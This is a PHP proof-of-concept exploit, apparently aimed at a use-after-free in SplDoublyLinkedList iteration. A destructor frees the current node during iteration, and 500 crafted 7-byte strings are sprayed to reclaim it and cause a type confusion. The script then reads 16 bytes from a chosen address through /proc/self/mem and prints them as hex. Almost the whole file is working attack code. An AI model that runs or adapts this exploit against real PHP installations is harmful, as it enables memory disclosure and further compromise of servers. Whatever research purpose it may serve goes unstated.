<?php
error_reporting(0);

$addr_str = getenv('READ_TARGET_ADDR');
if ($addr_str === false) exit(1);
$target = intval($addr_str, 16);

$list = new SplDoublyLinkedList();
$list->setIteratorMode(
    SplDoublyLinkedList::IT_MODE_FIFO |
    SplDoublyLinkedList::IT_MODE_DELETE
);

class Reader {
    private SplDoublyLinkedList $list;

    public function __construct(SplDoublyLinkedList $list) {
        $this->list = $list;
    }

    public function __destruct() {
        if ($this->list->count() > 0) {
            $this->list->offsetUnset(0);

            // Spray bin-32 with 7-byte strings to reclaim the freed node.
            // pack() creates a fresh zend_string each call (no interning).
            // val[0..3] = type_info overlay → IS_LONG (0x04) for safe read.
            // val[4..6]+'\0' = u2 overlay (SPL_LLIST_RC) → start at 2.
            $spray = [];
            for ($i = 0; $i < 500; $i++) {
                $spray[] = pack("C7", 0x04, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00);
            }
            $GLOBALS['_spray'] = $spray;
        }
    }
}

$list->push(new Reader($list));
$list->push(new stdClass());

$iteration = 0;
foreach ($list as $item) {
    $iteration++;
    if ($iteration === 1) {
        // First iteration: $item = Reader object.
        // Let the loop continue so next()/move_forward triggers the destructor.
        unset($item);
        continue;
    }

    // Second iteration: $item is the type-confused zval from the reclaimed node.
    // With IS_LONG (type 4) spray: $item = 7 (the zend_string length field).

    // Try reading the target via SplFileObject on /proc/self/mem.
    try {
        $mem = new SplFileObject('/proc/self/mem', 'rb');
        $mem->fseek($target);
        $raw = $mem->fread(16);
        if (strlen($raw) >= 16) {
            echo bin2hex($raw);
        }
    } catch (\Throwable $e) {}

    break;
}
